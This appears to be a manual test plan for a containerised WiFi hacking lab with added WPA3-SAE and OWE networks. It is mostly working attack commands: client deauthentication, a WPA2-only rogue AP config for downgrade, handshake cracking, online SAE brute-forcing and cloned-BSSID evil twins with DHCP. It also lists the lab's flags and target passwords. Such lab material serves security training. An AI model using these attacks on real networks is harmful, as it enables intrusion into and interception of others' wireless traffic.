# WiFi Lab — Test Plan for WPA3-SAE & OWE Networks

Manual verification steps for the new SAE (Network 6) and OWE (Network 7) additions.
Run all commands from inside the attacker container unless noted otherwise.

---

## Prerequisites

```bash
# Start the lab (host)
sudo ./setup.sh -v
```

Verify output shows:
- `Loading mac80211_hwsim with 23 virtual radios`
- `Created 23 virtual radios`
- All 7 APs healthy
- Networks 6 and 7 listed in status output

---

## Test 1: Infrastructure Verification

### 1.1 All containers running

```bash
# From host
docker ps --format '{{.Names}} {{.Status}}' | grep wifi-lab | sort
```

Expected: 21 containers (7 APs + 7 router-webs + 6 clients + 1 attacker), all `Up`.

### 1.2 SAE AP healthy

```bash
# From host
docker inspect --format='{{.State.Health.Status}}' wifi-lab-sae-ap
```

Expected: `healthy`

```bash
# From host — verify hostapd is running with SAE
docker exec wifi-lab-sae-ap iw dev wlan0 info
```

Expected: `type AP`, `ssid CorpNet-WPA3`, `channel 2`

### 1.3 OWE AP healthy

```bash
docker inspect --format='{{.State.Health.Status}}' wifi-lab-owe-ap
```

Expected: `healthy`

```bash
# Verify dual-BSS — both wlan0 and wlan0_1 should exist
docker exec wifi-lab-owe-ap iw dev
```

Expected: Two interfaces — `wlan0` (OWE BSS) and `wlan0_1` (Open BSS), both `type AP`, channel 7.

### 1.4 SAE client connected

```bash
docker logs wifi-lab-sae-client 2>&1 | tail -5
```

Expected: `Connected! IP: 10.0.5.x` and periodic `Login request sent` messages.

### 1.5 OWE client connected

```bash
docker logs wifi-lab-owe-client 2>&1 | tail -5
```

Expected: `Connected! IP: 10.0.6.x` and periodic `Login request sent` messages.

### 1.6 Router-web flags accessible

```bash
# SAE flag (from inside sae-client or sae-ap namespace)
docker exec wifi-lab-sae-ap curl -s -c /tmp/c -b /tmp/c -X POST \
    -d "username=admin&password=admin" -L http://10.0.5.1/login | grep FLAG
```

Expected: `FLAG{s4e_d0wngr4d3d_tr4ns1t10n}`

```bash
# OWE flag
docker exec wifi-lab-owe-ap curl -s -c /tmp/c -b /tmp/c -X POST \
    -d "username=admin&password=admin" -L http://10.0.6.1/login | grep FLAG
```

Expected: `FLAG{0w3_tr4ns1t10n_pwn3d}`

---

## Test 2: Attacker Recon

### 2.1 All 7 networks visible

```bash
# Inside attacker
ip link set wlan1 down
iw dev wlan1 set type monitor
ip link set wlan1 up
airodump-ng wlan1 --output-format csv -w /tmp/scan_test &
sleep 15
kill %1 2>/dev/null

# Check for all SSIDs
grep -E "CorpNet-WPA3|CorpNet-Guest" /tmp/scan_test-01.csv
```

Expected: Both `CorpNet-WPA3` (ch 2, BSSID DC:A6:32:F1:5A:05) and `CorpNet-Guest` (ch 7, BSSID DC:A6:32:F1:5A:17) appear.

### 2.2 SAE transition mode identifiable

```bash
airodump-ng -c 2 --bssid DC:A6:32:F1:5A:05 wlan1
```

Expected: Shows WPA2/WPA3 or SAE in the cipher/auth column. A connected client should be visible.

### 2.3 OWE dual-BSS visible

```bash
airodump-ng -c 7 wlan1
```

Expected: Two BSSIDs on channel 7 — `DC:A6:32:F1:5A:16` (OWE, possibly hidden SSID) and `DC:A6:32:F1:5A:17` (Open, `CorpNet-Guest`).

### 2.4 New wordlist present

```bash
wc -l /opt/wordlists/wpa3-wordlist.txt
grep -c "Butterfly7!" /opt/wordlists/wpa3-wordlist.txt
```

Expected: ~200 lines, target password present exactly once.

### 2.5 New tools installed

```bash
which wacker || ls /opt/wacker/wacker.py
ls /opt/eaphammer/eaphammer
ls /opt/wifi-framework/
```

Expected: All paths exist.

---

## Test 3: SAE Downgrade Attack (Attack 9)

This is the primary SAE attack — exploit transition mode to force WPA2 fallback.

### 3.1 Set up monitor + capture

```bash
# Terminal 1 — monitor on channel 2
ip link set wlan1 down
iw dev wlan1 set type monitor
ip link set wlan1 up
airodump-ng -c 2 --bssid DC:A6:32:F1:5A:05 -w /opt/loot/sae_test wlan1
```

### 3.2 Create WPA2-only rogue AP

```bash
# Terminal 2 — rogue AP offering WPA2 only
cat > /tmp/sae-downgrade.conf <<EOF
interface=wlan2
driver=nl80211
ssid=CorpNet-WPA3
channel=2
hw_mode=g
wpa=2
wpa_passphrase=doesntmatter
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
EOF
ip link set wlan2 down
iw dev wlan2 set type managed
ip link set wlan2 up
hostapd /tmp/sae-downgrade.conf
```

Expected: hostapd starts successfully on wlan2.

### 3.3 Deauth client

```bash
# Terminal 3 — or use wlan1 between captures
aireplay-ng -0 20 -a DC:A6:32:F1:5A:05 wlan1
```

Expected: Deauth frames sent. Client log shows `Lost connection (deauthed?). Reconnecting...`

### 3.4 Capture handshake

Watch airodump-ng (Terminal 1) for `WPA handshake: DC:A6:32:F1:5A:05` or client association to rogue AP (Terminal 2).

### 3.5 Crack

```bash
aircrack-ng -w /opt/wordlists/wpa3-wordlist.txt /opt/loot/sae_test-01.cap
```

Expected: `KEY FOUND! [ Butterfly7! ]`

### 3.6 Connect + get flag

```bash
# Clean up rogue AP first
killall hostapd 2>/dev/null
ip link set wlan1 down && iw dev wlan1 set type managed && ip link set wlan1 up
wpa_supplicant -i wlan1 -c <(wpa_passphrase "CorpNet-WPA3" "Butterfly7!") -B
dhclient wlan1
curl -s -c /tmp/c -b /tmp/c -X POST http://10.0.5.1/login \
    -d "username=admin&password=admin" -L | grep -oP 'FLAG\{[^}]+\}'
```

Expected: `FLAG{s4e_d0wngr4d3d_tr4ns1t10n}`

### 3.7 Cleanup

```bash
killall wpa_supplicant hostapd 2>/dev/null
ip addr flush dev wlan1
ip addr flush dev wlan2
```

---

## Test 4: SAE Online Brute-Force (Attack 10)

### 4.1 Run wacker

```bash
ip link set wlan1 down && iw dev wlan1 set type managed && ip link set wlan1 up
wacker --wordlist /opt/wordlists/wpa3-wordlist.txt \
    --interface wlan1 --bssid dc:a6:32:f1:5a:05 \
    --ssid CorpNet-WPA3 --freq 2417
```

Expected: wacker iterates through passwords, eventually finds `Butterfly7!`.

> **Note:** wacker requires its bundled patched wpa_supplicant. If wacker fails to build/run, this attack can be skipped — SAE brute-force concept is demonstrated, and the tool dependency is documented as a known risk.

### 4.2 Cleanup

```bash
killall wpa_supplicant 2>/dev/null
```

---

## Test 5: SAE Collider Evil Twin (Attack 11)

### 5.1 Rogue open AP with cloned BSSID

```bash
ip link set wlan2 down && iw dev wlan2 set type managed && ip link set wlan2 up
macchanger -m dc:a6:32:f1:5a:05 wlan2

cat > /tmp/sae-collider.conf <<EOF
interface=wlan2
driver=nl80211
ssid=CorpNet-WPA3
channel=2
hw_mode=g
EOF
hostapd /tmp/sae-collider.conf &
sleep 2
```

Expected: Rogue open AP starts with BSSID `DC:A6:32:F1:5A:05`.

### 5.2 Verify BSSID collision visible

```bash
ip link set wlan1 down && iw dev wlan1 set type monitor && ip link set wlan1 up
airodump-ng -c 2 wlan1
```

Expected: Two entries for `CorpNet-WPA3` — one encrypted (real SAE AP), one open (rogue).

### 5.3 Cleanup

```bash
killall hostapd 2>/dev/null
```

---

## Test 6: OWE Evil Twin (Attack 12)

### 6.1 Clone open transition BSS

```bash
ip link set wlan2 down && iw dev wlan2 set type managed && ip link set wlan2 up
macchanger -m dc:a6:32:f1:5a:17 wlan2

cat > /tmp/owe-evil.conf <<EOF
interface=wlan2
driver=nl80211
ssid=CorpNet-Guest
channel=7
hw_mode=g
EOF
hostapd /tmp/owe-evil.conf &
sleep 2
```

Expected: Rogue open AP starts, cloning the OWE transition BSS BSSID.

### 6.2 Set up DHCP

```bash
ip addr add 10.0.6.1/24 dev wlan2
dnsmasq --interface=wlan2 --dhcp-range=10.0.6.10,10.0.6.100 \
    --address=/#/10.0.6.1 --no-daemon &
```

Expected: DHCP server running, ready to assign IPs.

### 6.3 Deauth OWE client

```bash
ip link set wlan1 down && iw dev wlan1 set type monitor && ip link set wlan1 up
aireplay-ng -0 10 -a DC:A6:32:F1:5A:17 wlan1
```

Expected: Deauth frames sent to open BSS BSSID.

### 6.4 Verify client falls to rogue

Check dnsmasq output for DHCP lease, or:

```bash
# Check if OWE client reconnected to the rogue
docker logs wifi-lab-owe-client 2>&1 | tail -10
```

Expected: Client shows reconnection activity.

### 6.5 Cleanup

```bash
killall hostapd dnsmasq 2>/dev/null
ip addr flush dev wlan2
```

---

## Test 7: OWE Transition Mode Attack (Attack 13)

### 7.1 Clone both BSSIDs

```bash
# Rogue "OWE" BSS (actually open)
cat > /tmp/owe-rogue1.conf <<EOF
interface=wlan2
driver=nl80211
bssid=dc:a6:32:f1:5a:16
ssid=CorpNet-Guest
channel=7
hw_mode=g
EOF
ip link set wlan2 down && iw dev wlan2 set type managed && ip link set wlan2 up
hostapd /tmp/owe-rogue1.conf &
sleep 1

# Rogue open BSS
ip link set wlan3 down && iw dev wlan3 set type managed && ip link set wlan3 up
macchanger -m dc:a6:32:f1:5a:17 wlan3
cat > /tmp/owe-rogue2.conf <<EOF
interface=wlan3
driver=nl80211
ssid=CorpNet-Guest
channel=7
hw_mode=g
EOF
hostapd /tmp/owe-rogue2.conf &
sleep 1
```

Expected: Both rogue APs start.

### 7.2 Verify dual rogue visible

```bash
ip link set wlan1 down && iw dev wlan1 set type monitor && ip link set wlan1 up
airodump-ng -c 7 wlan1
```

Expected: Multiple `CorpNet-Guest` entries on channel 7 — real OWE + real Open + rogue copies.

### 7.3 Cleanup

```bash
killall hostapd 2>/dev/null
ip addr flush dev wlan2 2>/dev/null
ip addr flush dev wlan3 2>/dev/null
```

---

## Test 8: Existing Networks Unbroken

Quick sanity check that the 5 original networks still work with the expanded radio pool.

### 8.1 All original APs broadcasting

```bash
ip link set wlan1 down && iw dev wlan1 set type monitor && ip link set wlan1 up
airodump-ng wlan1 --output-format csv -w /tmp/regression &
sleep 20
kill %1 2>/dev/null
grep -cE "CorpNet[^-]" /tmp/regression-01.csv     # WPA2
grep -c "CorpNet-Legacy" /tmp/regression-01.csv     # WEP
grep -c "CorpNet-IoT" /tmp/regression-01.csv        # WPS
grep -c "CorpNet-Secure" /tmp/regression-01.csv     # Enterprise
grep -c "CorpNet-CertAuth" /tmp/regression-01.csv   # EAP-TLS
```

Expected: All 5 return at least 1 match.

### 8.2 WPA2 handshake still capturable

```bash
airodump-ng -c 6 --bssid DC:A6:32:F1:4E:B0 -w /opt/loot/regression_wpa2 wlan1 &
sleep 5
aireplay-ng -0 5 -a DC:A6:32:F1:4E:B0 wlan1
sleep 10
kill %1 2>/dev/null
aircrack-ng -w /opt/wordlists/rockyou-top10k.txt /opt/loot/regression_wpa2-01.cap
```

Expected: `KEY FOUND! [ sunshine1 ]`

---

## Known Risks / Fallbacks

| Issue | Symptom | Fallback |
|-------|---------|----------|
| SAE handshake fails on hwsim | sae-client logs `Not associated yet` repeatedly | Check kernel 6.19+ supports SAE on hwsim. Try `sae_pwe=0` or `sae_pwe=1` in hostapd.conf |
| OWE dual-BSS not supported | `wlan0_1` never appears in owe-ap | Remove `bss=` from hostapd.conf, run single OWE BSS. Evil twin still works, just not transition mode attack |
| wacker build/run fails | `wacker: command not found` or Python errors | Skip Attack 10 — SAE brute-force concept is proven by downgrade attack |
| eaphammer deps fail | Import errors | Not critical — core attacks use hostapd-mana directly |
| Client doesn't downgrade | No WPA2 handshake captured after deauth | Increase deauth count (`-0 50`), try continuous deauth (`-0 0`), or use mdk4 for targeted deauth |
